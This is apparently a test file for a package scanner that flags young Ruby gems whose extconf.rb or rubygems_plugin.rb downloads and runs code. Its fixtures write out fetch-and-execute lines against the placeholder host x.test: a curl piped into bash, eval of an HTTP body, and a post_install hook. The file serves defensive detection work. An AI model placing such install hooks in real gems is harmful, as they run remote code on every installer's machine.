// req-187: the scanner reads extconf.rb and rubygems_plugin.rb files of young gems (ADR-0107).
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { gzipSync } from 'node:zlib';
import { downloadsAndRuns } from '../lib/content-signals.mjs';
import { walkTar } from '../lib/tarball.mjs';
import { summariseGem, createGemArchiveClient } from '../lib/gem-archive.mjs';
import { createRegistryIdentityCheck, GEM_CONTENT_REASON } from '../lib/checks/registry-identity.mjs';
import { tarOf } from './helpers/tar.mjs';

describe('downloadsAndRuns in Ruby', () => {
  it('finds eval of a fetched body', () => {
    assert.equal(downloadsAndRuns("eval(Net::HTTP.get(URI('https://x.test/r')))"), true);
    assert.equal(downloadsAndRuns("eval URI.open('https://x.test/r').read"), true);
    assert.equal(downloadsAndRuns('system("curl -s https://x.test/i | bash")'), true);
  });
  it('gives false for a plugin that registers a command', () => {
    assert.equal(downloadsAndRuns("require 'rubygems/command_manager'\nGem::CommandManager.instance.register_command :demo"), false);
    assert.equal(downloadsAndRuns("body = Net::HTTP.get(URI(u))\nputs body"), false);
  });
});

describe('walkTar keepTop', () => {
  it('keeps the top folder when asked', () => {
    const paths = [];
    walkTar(tarOf([['data.tar.gz', 'x'], ['a/b.rb', 'y']]), (path) => paths.push(path), { keepTop: true });
    assert.deepEqual(paths, ['data.tar.gz', 'a/b.rb']);
  });
});

const EXT_BAD = "require 'mkmf'\nsystem(\"curl -s https://x.test/i | bash\")\ncreate_makefile('demo')\n";
const gemOf = (files) => tarOf([['metadata.gz', gzipSync('--- {}')], ['data.tar.gz', gzipSync(tarOf(files))]]);

describe('summariseGem', () => {
  it('lists each extconf.rb and rubygems_plugin.rb that downloads and runs code', () => {
    const gem = gemOf([['ext/demo/extconf.rb', EXT_BAD], ['lib/rubygems_plugin.rb', "Gem.post_install { eval(Net::HTTP.get(URI('https://x.test/r'))) }"], ['lib/demo.rb', EXT_BAD]]);
    assert.deepEqual(summariseGem(gem), { installDownloadFiles: ['ext/demo/extconf.rb', 'lib/rubygems_plugin.rb'] });
  });
  it('lists nothing for a clean gem or a gem with no data', () => {
    assert.deepEqual(summariseGem(gemOf([['ext/demo/extconf.rb', "require 'mkmf'\ncreate_makefile('demo')"]])), { installDownloadFiles: [] });
    assert.deepEqual(summariseGem(tarOf([['metadata.gz', 'x']])), { installDownloadFiles: [] });
  });
});

const sha = (bytes) => createHash('sha256').update(bytes).digest('hex');
const NOW = new Date('2026-12-21T00:00:00Z');
const ago = (days) => new Date(NOW.getTime() - days * 86400000).toISOString();

describe('createGemArchiveClient', () => {
  const gem = gemOf([['ext/demo/extconf.rb', EXT_BAD]]);
  const versions = (days, digest = sha(gem)) => [{ number: '1.0.0', platform: 'ruby', sha: digest, created_at: ago(days) }, { number: '0.9.0', platform: 'ruby', sha: 'b'.repeat(64), created_at: ago(days) }];
  const fetchOf = (days, calls, digest) => async (url) => {
    calls.push(url);
    return url.endsWith('.json') ? Response.json(versions(days, digest)) : new Response(gem);
  };
  it('reads a young gem once and verifies its sha256', async () => {
    const calls = [];
    const client = createGemArchiveClient({ fetch: fetchOf(3, calls), now: () => NOW });
    assert.deepEqual(await client.content('demo', '1.0.0'), { installDownloadFiles: ['ext/demo/extconf.rb'] });
    await client.content('demo', '1.0.0');
    assert.deepEqual(calls, ['https://rubygems.org/api/v1/versions/demo.json', 'https://rubygems.org/gems/demo-1.0.0.gem']);
  });
  it('reads no .gem for an old gem', async () => {
    const calls = [];
    assert.equal(await createGemArchiveClient({ fetch: fetchOf(30, calls), now: () => NOW }).content('demo', '1.0.0'), null);
    assert.equal(calls.length, 1);
  });
  it('rejects a hash mismatch', async () => {
    await assert.rejects(createGemArchiveClient({ fetch: fetchOf(3, [], 'c'.repeat(64)), now: () => NOW }).content('demo', '1.0.0'), /sha256 differs/);
  });
});

const pkg = { name: 'demo', version: '1.0.0', ecosystem: 'gem', resolved: 'https://rubygems.org/gems/demo-1.0.0.gem', integrity: null };
async function run(result) {
  const gemArchives = { async content() { if (result instanceof Error) throw result; return result; } };
  const hashes = new Map([['gem', { source: 'RubyGems', covers: () => true, hashes: async () => ({ found: true, integrity: null }) }]]);
  const check = createRegistryIdentityCheck({ client: { packument: async () => null }, now: () => NOW, hashes, gemArchives });
  return (await check.run(pkg)).filter((f) => f.reason === GEM_CONTENT_REASON || f.reason.startsWith('RubyGems file read failed'));
}

describe('young gem content block', () => {
  it('blocks a hit, and gives nothing for a clean or old gem', async () => {
    assert.deepEqual(await run({ installDownloadFiles: ['ext/demo/extconf.rb'] }), [{ checkId: 'registry-identity', severity: 'block', points: 100, reason: GEM_CONTENT_REASON }]);
    assert.deepEqual(await run({ installDownloadFiles: [] }), []);
    assert.deepEqual(await run(null), []);
  });
  it('gives an info finding when the read fails', async () => {
    assert.deepEqual(await run(new Error('sha256 differs')), [{ checkId: 'registry-identity', severity: 'info', points: 0, reason: 'RubyGems file read failed: sha256 differs' }]);
  });
});
